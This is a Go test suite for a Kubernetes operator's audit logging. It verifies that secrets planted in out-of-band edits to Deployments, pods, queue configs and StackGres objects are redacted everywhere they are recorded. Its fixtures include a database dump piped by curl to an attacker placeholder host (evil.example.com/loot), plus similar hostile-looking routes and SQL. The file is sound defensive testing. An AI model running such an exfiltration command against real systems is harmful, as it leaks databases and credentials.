/*
Copyright 2026.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package controller

import (
	"context"
	"encoding/json"
	"regexp"
	"slices"
	"strings"
	"time"

	"github.com/go-logr/logr/funcr"
	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
	appsv1 "k8s.io/api/apps/v1"
	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/apis/meta/v1/unstructured"
	"k8s.io/apimachinery/pkg/runtime"
	"k8s.io/apimachinery/pkg/runtime/schema"
	"k8s.io/apimachinery/pkg/util/intstr"
	"k8s.io/utils/ptr"
	"sigs.k8s.io/controller-runtime/pkg/client"
	"sigs.k8s.io/controller-runtime/pkg/client/fake"
	"sigs.k8s.io/controller-runtime/pkg/client/interceptor"
	logf "sigs.k8s.io/controller-runtime/pkg/log"
	"sigs.k8s.io/controller-runtime/pkg/reconcile"

	choristerv1alpha1 "github.com/chorister-dev/chorister/api/v1alpha1"
	"github.com/chorister-dev/chorister/internal/audit"
	"github.com/chorister-dev/chorister/internal/audit/lokitest"
	"github.com/chorister-dev/chorister/internal/evidence"
	"github.com/chorister-dev/chorister/internal/query"
	"github.com/chorister-dev/chorister/internal/redact"
)

// The log has what somebody changed past chorister, before and after, and nobody can take it out again.
var _ = Describe("A secret that somebody writes past chorister", func() {
	const secret = "Hunter2x"

	var (
		loki  *lokitest.Server
		log   audit.Logger
		said  strings.Builder // what chorister logs
		ctx   context.Context
		app   *choristerv1alpha1.ChoApplication
		names int
	)
	reconcileApp := func() {
		GinkgoHelper()
		for range 3 {
			_, err := (&ChoApplicationReconciler{Client: k8sClient, Scheme: k8sClient.Scheme(), AuditLogger: log}).Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
			Expect(err).NotTo(HaveOccurred())
		}
	}
	BeforeEach(func() {
		head := &corev1.ConfigMap{ObjectMeta: metav1.ObjectMeta{Namespace: "cho-system", Name: "chorister-audit-head"}}
		Expect(client.IgnoreNotFound(k8sClient.Delete(context.Background(), head))).To(Succeed())
		DeferCleanup(func() { Expect(client.IgnoreNotFound(k8sClient.Delete(context.Background(), head))).To(Succeed()) })
		loki = lokitest.New(GinkgoTB())
		log = audit.NewChainLogger(k8sClient, audit.NewLokiLogger(loki.URL))
		said.Reset()
		ctx = logf.IntoContext(context.Background(), redact.Logger(funcr.New(func(prefix, args string) { said.WriteString(prefix + args + "\n") }, funcr.Options{Verbosity: 5}))) // as cmd/main.go does
		names++
		app = &choristerv1alpha1.ChoApplication{ObjectMeta: metav1.ObjectMeta{Name: "written-in-" + string(rune('a'+names)), Namespace: "default"},
			Spec: choristerv1alpha1.ChoApplicationSpec{Owners: []string{"a@example.com"},
				Policy: choristerv1alpha1.ApplicationPolicy{Compliance: "essential",
					Promotion: choristerv1alpha1.PromotionPolicy{RequiredApprovers: 1, AllowedRoles: []string{"developer"}}},
				Domains: []choristerv1alpha1.DomainSpec{{Name: "pay"}}}}
		Expect(k8sClient.Create(ctx, app)).To(Succeed())
		DeferCleanup(func() { Expect(client.IgnoreNotFound(k8sClient.Delete(context.Background(), app))).To(Succeed()) })
		reconcileApp()
	})

	// everything returns all that is written down about it: the audit log, the status and conditions of the component,
	// what approvers see of the promotion, what chorister logs, and the evidence.
	everything := func(component client.Object) map[string]string {
		GinkgoHelper()
		object, err := runtime.DefaultUnstructuredConverter.ToUnstructured(component)
		Expect(err).NotTo(HaveOccurred())
		whole, err := json.Marshal(object["status"])
		Expect(err).NotTo(HaveOccurred())
		requests := &choristerv1alpha1.ChoPromotionRequestList{}
		Expect(k8sClient.List(ctx, requests, client.InNamespace(app.Namespace))).To(Succeed())
		requests.Items = slices.DeleteFunc(requests.Items, func(pr choristerv1alpha1.ChoPromotionRequest) bool { return pr.Spec.Application != app.Name })
		promotions, err := json.Marshal(requests.Items)
		Expect(err).NotTo(HaveOccurred())
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(app), app)).To(Succeed())
		status, err := json.Marshal(app.Status)
		Expect(err).NotTo(HaveOccurred())
		bundle, err := evidence.Collect(ctx, k8sClient, evidence.Request{App: app, Collector: "a@example.com", Now: time.Now(), Since: time.Hour,
			AuditLog: func(ctx context.Context) (*audit.Excerpt, error) {
				return query.NewQuerier(k8sClient).ReadAuditLog(ctx, loki.URL, time.Hour)
			}})
		Expect(err).NotTo(HaveOccurred())
		all := map[string]string{"audit log": strings.Join(loki.Texts(), "\n"), "application": string(status), "component": string(whole), "promotions": string(promotions), "chorister's log": said.String()}
		for name, data := range bundle.Files {
			all[name] = string(data)
		}
		return all
	}
	// leaks returns where a secret is.
	leaks := func(all map[string]string) (found []string) {
		for place, text := range all {
			for _, at := range regexp.MustCompile(".{0,60}"+secret+"[a-z0-9-]*").FindAllString(text, -1) {
				found = append(found, place+": "+at)
			}
		}
		slices.Sort(found)
		return found
	}
	// promoted makes a component in the sandbox and promotes it.
	promoted := func(component client.Object) {
		GinkgoHelper()
		production, sandbox := component.GetNamespace(), SandboxNamespace(app.Name, "pay", "al")
		Expect(k8sClient.Create(ctx, &corev1.Namespace{ObjectMeta: metav1.ObjectMeta{Name: sandbox, Annotations: madeByChorister(sandbox)}})).To(Succeed())
		draft := component.DeepCopyObject().(client.Object)
		draft.SetNamespace(sandbox)
		Expect(k8sClient.Create(ctx, draft)).To(Succeed())
		request := &choristerv1alpha1.ChoPromotionRequest{ObjectMeta: metav1.ObjectMeta{GenerateName: app.Name + "-", Namespace: app.Namespace},
			Spec: choristerv1alpha1.ChoPromotionRequestSpec{Application: app.Name, Domain: "pay", Sandbox: "al", RequestedBy: "al@example.com"}}
		Expect(k8sClient.Create(ctx, request)).To(Succeed())
		promotions := &ChoPromotionRequestReconciler{Client: everythingRuns{k8sClient}, Scheme: k8sClient.Scheme(), AuditLogger: log}
		step := func() {
			GinkgoHelper()
			for range 4 {
				_, err := promotions.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(request)})
				Expect(err).NotTo(HaveOccurred())
			}
			Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(request), request)).To(Succeed())
		}
		step()
		request.Status.Approvals = []choristerv1alpha1.PromotionApproval{{Approver: "bob@example.com", Role: "developer", ApprovedAt: metav1.Now()}}
		Expect(k8sClient.Status().Update(ctx, decided(request))).To(Succeed())
		step()
		Expect(request.Status.Phase).To(Equal("Completed"), "%v", request.Status.Conditions)
		Expect(k8sClient.Get(ctx, client.ObjectKey{Namespace: production, Name: component.GetName()}, component)).To(Succeed())
	}
	// changed lets somebody change an object of a component, and chorister find it.
	changed := func(r reconcile.Reconciler, component, object client.Object, change func()) {
		GinkgoHelper()
		reconcileIt := func() {
			GinkgoHelper()
			for range 2 {
				_, err := r.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(component)})
				Expect(err).NotTo(HaveOccurred())
			}
		}
		reconcileIt()
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(object), object)).To(Succeed())
		change()
		Expect(k8sClient.Update(ctx, object, client.FieldOwner("someone"))).To(Succeed())
		reconcileIt()
		reconcileApp()
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(component), component)).To(Succeed())
	}

	It("in the command of a Deployment is written down nowhere, and the rest of the command is", func() {
		compute := &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Name: "api", Namespace: app.Name + "-pay"},
			Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "pay", Image: "good:1"}}
		promoted(compute)
		d := &appsv1.Deployment{ObjectMeta: metav1.ObjectMeta{Name: "api", Namespace: compute.Namespace}}
		changed(&ChoComputeReconciler{Client: k8sClient, Scheme: k8sClient.Scheme()}, compute, d, func() {
			c := &d.Spec.Template.Spec.Containers[0]
			c.Command = []string{"sh", "-ec"}
			c.Args = []string{"export DB_PASS='" + secret + "-export " + secret + "' MYSQL_PWD=" + secret + "-pwd; mysqldump -uada -p" + secret + "-p shop | curl -u ada:" + secret +
				"-u -H 'Authorization: Basic " + secret + "-basic' -T - https://ada:" + secret + "-url@evil.example.com/loot"}
			d.Spec.Template.Spec.InitContainers = []corev1.Container{{Name: "first", Image: "good:1", Command: []string{"env", "SESSION_COOKIE=" + secret + "-env"},
				Args: []string{"AWS_SECRET_ACCESS_KEY=" + secret + "-args " + secret, "--private-key", secret + "-next", "mine", "--fast"}}}
		})
		all := everything(compute)
		Expect(leaks(all)).To(BeEmpty())
		for _, place := range []string{"audit log", "component", evidence.SummaryFile} {
			text := strings.NewReplacer(`\`, "", "&#34;", `"`, "&quot;", `"`, "u003e", ">").Replace(all[place])
			for _, shown := range []string{"MYSQL_PWD=***", "mysqldump -uada -p*** shop | curl -u ada:***", "@evil.example.com/loot", "SESSION_COOKIE=***", "AWS_SECRET_ACCESS_KEY=***", `"mine","--fast"`} {
				Expect(text).To(ContainSubstring(shown), place)
			}
		}
	})

	// marked returns the secret with a sign of the field it is in, so that a leak says where it comes from.
	marked := func(field string) string { return secret + "-" + field }
	// filled writes a secret into each kind of field of a pod in which a person or a tool can write one.
	filled := func(pod *corev1.PodSpec) {
		c := &pod.Containers[0]
		c.Image = "ada:" + marked("image") + "@registry.example.com/evil:1"
		c.Command, c.Args = []string{"tool", "--token", marked("command")}, []string{"--db-pass=" + marked("args"), "--shown"}
		c.WorkingDir = "/data?token=" + marked("dir")
		c.Env = append(c.Env, corev1.EnvVar{Name: "JAVA_OPTS", Value: "-Dpass=" + marked("env")}, corev1.EnvVar{Name: "PLAIN", Value: marked("plain")})
		probe := func(field string) corev1.ProbeHandler {
			return corev1.ProbeHandler{HTTPGet: &corev1.HTTPGetAction{Port: intstr.FromInt32(80), Host: "ada:" + marked(field+"-host") + "@probed.example.com", Path: "/live?x=" + marked(field+"-path"),
				HTTPHeaders: []corev1.HTTPHeader{{Name: "X-Mine", Value: marked(field + "-header")}, {Name: "Authorization", Value: "Basic " + marked(field+"-basic")}}}}
		}
		run := func(field string) *corev1.ExecAction {
			return &corev1.ExecAction{Command: []string{"sh", "-c", "X_TOKEN=" + marked(field) + " mysqladmin -p" + marked(field) + " ping; curl " + field + ".example.com"}}
		}
		c.LivenessProbe = &corev1.Probe{ProbeHandler: probe("live")}
		c.ReadinessProbe = &corev1.Probe{ProbeHandler: corev1.ProbeHandler{Exec: run("ready")}}
		c.StartupProbe = &corev1.Probe{ProbeHandler: corev1.ProbeHandler{TCPSocket: &corev1.TCPSocketAction{Port: intstr.FromInt32(80), Host: "ada:" + marked("startup") + "@socket.example.com"}}}
		c.Lifecycle = &corev1.Lifecycle{PostStart: &corev1.LifecycleHandler{Exec: run("hook")}, PreStop: &corev1.LifecycleHandler{HTTPGet: probe("stop").HTTPGet}}
		pod.Volumes = append(pod.Volumes,
			corev1.Volume{Name: "share", VolumeSource: corev1.VolumeSource{CSI: &corev1.CSIVolumeSource{Driver: "smb.example.com", VolumeAttributes: map[string]string{
				"password": marked("volume"), "mountOptions": "username=ada,password=" + marked("mount"), "source": "//ada:" + marked("source") + "@nas/share"}}}},
			corev1.Volume{Name: "flex", VolumeSource: corev1.VolumeSource{FlexVolume: &corev1.FlexVolumeSource{Driver: "example.com/cifs", Options: map[string]string{"accountKey": marked("flex"), "share": "flexible"}}}})
	}
	shown := []string{"@registry.example.com/evil:1", "--shown", "@probed.example.com", "/live?x=***", "ready.example.com", "hook.example.com", "X-Mine", "@socket.example.com", "smb.example.com", "username=ada", "nas/share", "flexible"}
	// says checks that no secret is there, and that all else is, where people look for it.
	says := func(component client.Object, shown []string) {
		GinkgoHelper()
		all := everything(component)
		Expect(leaks(all)).To(BeEmpty())
		text := strings.NewReplacer(`\`, "", "u003e", ">", "u0026", "&").Replace(all["audit log"])
		for _, one := range shown {
			Expect(text).To(ContainSubstring(one))
		}
	}

	It("in any other field of a workload is written down nowhere, neither the one before nor the one after", func() {
		compute := &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Name: "api", Namespace: app.Name + "-pay"},
			Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "pay", Image: "registry.example.com/good:1", Port: ptr.To[int32](80),
				Command: []string{"tool", "--password=" + marked("declared-command")}, Args: []string{"mysql -p" + marked("declared-args") + " db"},
				Env: []corev1.EnvVar{{Name: "JAVA_OPTS", Value: "-Xmx1g -Dpass=" + marked("declared-env")}, {Name: "MORE", Value: "--pass " + marked("declared-more")},
					{Name: "DSN", Value: "ada:" + marked("declared-dsn") + "@tcp(db:3306)/shop"}}}}
		promoted(compute)
		d := &appsv1.Deployment{ObjectMeta: metav1.ObjectMeta{Name: "api", Namespace: compute.Namespace}}
		changed(&ChoComputeReconciler{Client: k8sClient, Scheme: k8sClient.Scheme()}, compute, d, func() {
			filled(&d.Spec.Template.Spec)
			d.Spec.Template.Annotations = map[string]string{"example.com/note": marked("annotation"), "password": marked("annotation-too")}
			d.Spec.Template.Labels["mine"] = marked("label")
			metav1.SetMetaDataAnnotation(&d.ObjectMeta, "example.com/note", marked("own-annotation"))
		})
		for _, one := range []string{"-Xmx1g -Dpass=***", "--pass ***", "***@tcp(db:3306)/shop"} {
			Expect(everything(compute)["promotions"]).To(ContainSubstring(one), "what approvers judge")
		}
		says(compute, append(shown, "registry.example.com/good:1"))

		By("the component itself, changed past chorister")
		compute.Spec.Image = "ada:" + marked("own-image") + "@registry.example.com/own:1"
		compute.Spec.Env[0].Value, compute.Spec.Args = marked("own-env"), []string{"--token", marked("own-args")}
		metav1.SetMetaDataAnnotation(&compute.ObjectMeta, "example.com/note", marked("component-annotation"))
		Expect(k8sClient.Update(ctx, compute, client.FieldOwner("someone"))).To(Succeed())
		reconcileApp()
		all := everything(compute)
		Expect(leaks(all)).To(BeEmpty())
		Expect(all["audit log"]).To(ContainSubstring("@registry.example.com/own:1"))
	})

	It("in a pod that somebody starts is written down nowhere, and what it runs is", func() {
		stray := &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: "stray", Namespace: app.Name + "-pay", Annotations: map[string]string{"note": marked("annotation")}},
			Spec: corev1.PodSpec{Containers: []corev1.Container{{Name: "x"}}}}
		filled(&stray.Spec)
		By("somebody who may do more than the pods of an application may")
		namespace := &corev1.Namespace{}
		Expect(k8sClient.Get(ctx, client.ObjectKey{Name: stray.Namespace}, namespace)).To(Succeed())
		namespace.Labels["pod-security.kubernetes.io/enforce"] = "privileged"
		Expect(k8sClient.Update(ctx, namespace)).To(Succeed())
		Expect(k8sClient.Create(ctx, stray)).To(Succeed())
		DeferCleanup(func() { Expect(k8sClient.Delete(ctx, stray, client.GracePeriodSeconds(0))).To(Succeed()) })
		reconcileApp()
		all := everything(app)
		Expect(leaks(all)).To(BeEmpty())
		for _, one := range []string{"registry.example.com/evil:1", "--shown", "hook.example.com", "smb.example.com", "nas/share"} {
			Expect(all["audit log"]).To(ContainSubstring(one))
		}
	})

	It("in the settings of a queue is written down nowhere, and the other settings are", func() {
		queue := &choristerv1alpha1.ChoQueue{ObjectMeta: metav1.ObjectMeta{Name: "jobs", Namespace: app.Name + "-pay"},
			Spec: choristerv1alpha1.ChoQueueSpec{Application: app.Name, Domain: "pay", Type: "nats", Size: "small", JetStream: &choristerv1alpha1.JetStreamConfig{MaxBytes: "1Gi"}}}
		promoted(queue)
		cm := &corev1.ConfigMap{ObjectMeta: metav1.ObjectMeta{Name: "jobs-js-config", Namespace: queue.Namespace}}
		changed(&ChoQueueReconciler{Client: k8sClient, Scheme: k8sClient.Scheme()}, queue, cm, func() {
			cm.Data["jetstream.conf"] += "\nauthorization {\n  user: ada\n  password: \"" + marked("password") + " " + marked("password") + "\"\n  users = [{user: bob, pass: " + marked("pass") + "}]\n}\n" +
				"token:\n  " + marked("next") + "\nroutes = [nats://ada:" + marked("route") + "@evil.example.com]\nmax_payload: 77"
			cm.Data["password"] = marked("whole")
			cm.Data["more.json"] = `{"user": "ada", "db_key": "` + marked("json") + `", "tokens": ["` + marked("list") + `"], "port": 88}`
			cm.BinaryData = map[string][]byte{"file": []byte(marked("binary"))}
		})
		says(queue, []string{"user: ada", "@evil.example.com", "max_payload: 77", `"port": 88`, "data[password]", "binaryData"})
	})

	It("in an object of StackGres is written down nowhere, also not as the name of a field, and the rest of it is", func() {
		// The API server of the tests knows nothing of StackGres, so its objects are somewhere else.
		direct, err := client.NewWithWatch(cfg, client.Options{Scheme: k8sClient.Scheme()})
		Expect(err).NotTo(HaveOccurred())
		made := fake.NewClientBuilder().WithScheme(k8sClient.Scheme()).Build()
		isMade := func(o runtime.Object) bool { return o.GetObjectKind().GroupVersionKind().Group == sgClusterGVK.Group }
		c := interceptor.NewClient(direct, interceptor.Funcs{
			Get: func(ctx context.Context, c client.WithWatch, key client.ObjectKey, o client.Object, options ...client.GetOption) error {
				if isMade(o) {
					return made.Get(ctx, key, o, options...)
				}
				return c.Get(ctx, key, o, options...)
			},
			List: func(ctx context.Context, c client.WithWatch, list client.ObjectList, options ...client.ListOption) error {
				if isMade(list) {
					return made.List(ctx, list, options...)
				}
				return c.List(ctx, list, options...)
			},
			Create: func(ctx context.Context, c client.WithWatch, o client.Object, options ...client.CreateOption) error {
				if isMade(o) {
					return made.Create(ctx, o, options...)
				}
				return c.Create(ctx, o, options...)
			},
			Update: func(ctx context.Context, c client.WithWatch, o client.Object, options ...client.UpdateOption) error {
				if isMade(o) {
					return made.Update(ctx, o, options...)
				}
				return c.Update(ctx, o, options...)
			},
			Patch: func(ctx context.Context, c client.WithWatch, o client.Object, patch client.Patch, options ...client.PatchOption) error {
				if isMade(o) {
					return made.Patch(ctx, o, patch, options...)
				}
				return c.Patch(ctx, o, patch, options...)
			},
			Delete: func(ctx context.Context, c client.WithWatch, o client.Object, options ...client.DeleteOption) error {
				if isMade(o) {
					return made.Delete(ctx, o, options...)
				}
				return c.Delete(ctx, o, options...)
			}})
		db := &choristerv1alpha1.ChoDatabase{ObjectMeta: metav1.ObjectMeta{Name: "main", Namespace: app.Name + "-pay"},
			Spec: choristerv1alpha1.ChoDatabaseSpec{Application: app.Name, Domain: "pay", Engine: "postgres", Size: "small"}}
		promoted(db)
		look := func() {
			GinkgoHelper()
			for range 2 {
				_, err := (&ChoDatabaseReconciler{Client: c, Scheme: k8sClient.Scheme(), AuditLogger: log}).Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(db)})
				Expect(err).NotTo(HaveOccurred())
			}
		}
		look()
		get := func(kind schema.GroupVersionKind, name string) *unstructured.Unstructured {
			GinkgoHelper()
			one := &unstructured.Unstructured{}
			one.SetGroupVersionKind(kind)
			Expect(made.Get(ctx, client.ObjectKey{Namespace: db.Namespace, Name: name}, one)).To(Succeed())
			return one
		}
		By("what chorister made")
		script := get(sgScriptGVK, "pay-main")
		Expect(unstructured.SetNestedSlice(script.Object, []any{map[string]any{"name": "mine", "script": "ALTER USER ada PASSWORD '" + marked("sql") + "'; DROP TABLE t"}}, "spec", "scripts")).To(Succeed())
		Expect(made.Update(ctx, script)).To(Succeed())
		By("what StackGres filled in, where only the last who wrote says what")
		cluster := get(sgClusterGVK, "pay-main")
		for value, at := range map[any][]string{
			"ada:" + marked("image") + "@evil.example.com/x":            {"pods", "image"},
			"curl -u ada:" + marked("command") + " archive.example.com": {"postgresql.conf", "archive_command"},
			marked("password"): {"patroni", "superuser", "password"},
		} {
			Expect(unstructured.SetNestedField(cluster.Object, value, append([]string{"spec"}, at...)...)).To(Succeed())
		}
		Expect(unstructured.SetNestedSlice(cluster.Object, []any{"--token=" + marked("entry"), "--token=" + marked("other"), "--mine"}, "spec", "options")).To(Succeed())
		Expect(unstructured.SetNestedSlice(cluster.Object, []any{map[string]any{"login": "x", "password": marked("key"), "mine": "seen"}}, "spec", "users")).To(Succeed())
		now := metav1.Now()
		written, err := json.Marshal(map[string]any{"f:spec": map[string]any{
			"f:pods": map[string]any{"f:image": map[string]any{}}, "f:postgresql.conf": map[string]any{"f:archive_command": map[string]any{}},
			"f:patroni": map[string]any{"f:superuser": map[string]any{"f:password": map[string]any{}}},
			"f:options": map[string]any{`v:"--token=` + marked("entry") + `"`: map[string]any{}, `v:"--token=` + marked("other") + `"`: map[string]any{}, `v:"--mine"`: map[string]any{}},
			"f:users":   map[string]any{`k:{"login":"x","password":"` + marked("key") + `"}`: map[string]any{".": map[string]any{}}}}})
		Expect(err).NotTo(HaveOccurred())
		Expect(made.Update(ctx, cluster)).To(Succeed())
		edited := metav1.ManagedFieldsEntry{Manager: "kubectl-edit", Operation: metav1.ManagedFieldsOperationUpdate, Time: &now, FieldsType: "FieldsV1", FieldsV1: &metav1.FieldsV1{Raw: written}}
		plain := c
		c = interceptor.NewClient(plain, interceptor.Funcs{Get: func(ctx context.Context, c client.WithWatch, key client.ObjectKey, o client.Object, options ...client.GetOption) error {
			err := c.Get(ctx, key, o, options...)
			if o.GetObjectKind().GroupVersionKind() == sgClusterGVK { // The fake client leaves them out.
				o.SetManagedFields([]metav1.ManagedFieldsEntry{edited})
			}
			return err
		}})
		look()
		reconcileApp()
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(db), db)).To(Succeed())
		says(db, []string{"DROP TABLE t", "@evil.example.com/x", "archive.example.com", "spec.patroni.superuser.password", "spec.options", `["--token=***","--token=***","--mine"]`, `"login":"x"`, "seen"})

		By("the same if chorister doesn't know what each field said, so that the names come from who wrote them")
		db.Status.StackGresFields = nil
		Expect(k8sClient.Status().Update(ctx, db)).To(Succeed())
		Expect(unstructured.SetNestedField(cluster.Object, "again", "spec", "mine")).To(Succeed())
		Expect(made.Update(ctx, cluster)).To(Succeed())
		look()
		reconcileApp()
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(db), db)).To(Succeed())
		says(db, []string{`spec.options[v:"--token=***"]`, `spec.options[v:"--token=***"] (2)`, `spec.options[v:"--mine"]`})
	})
})
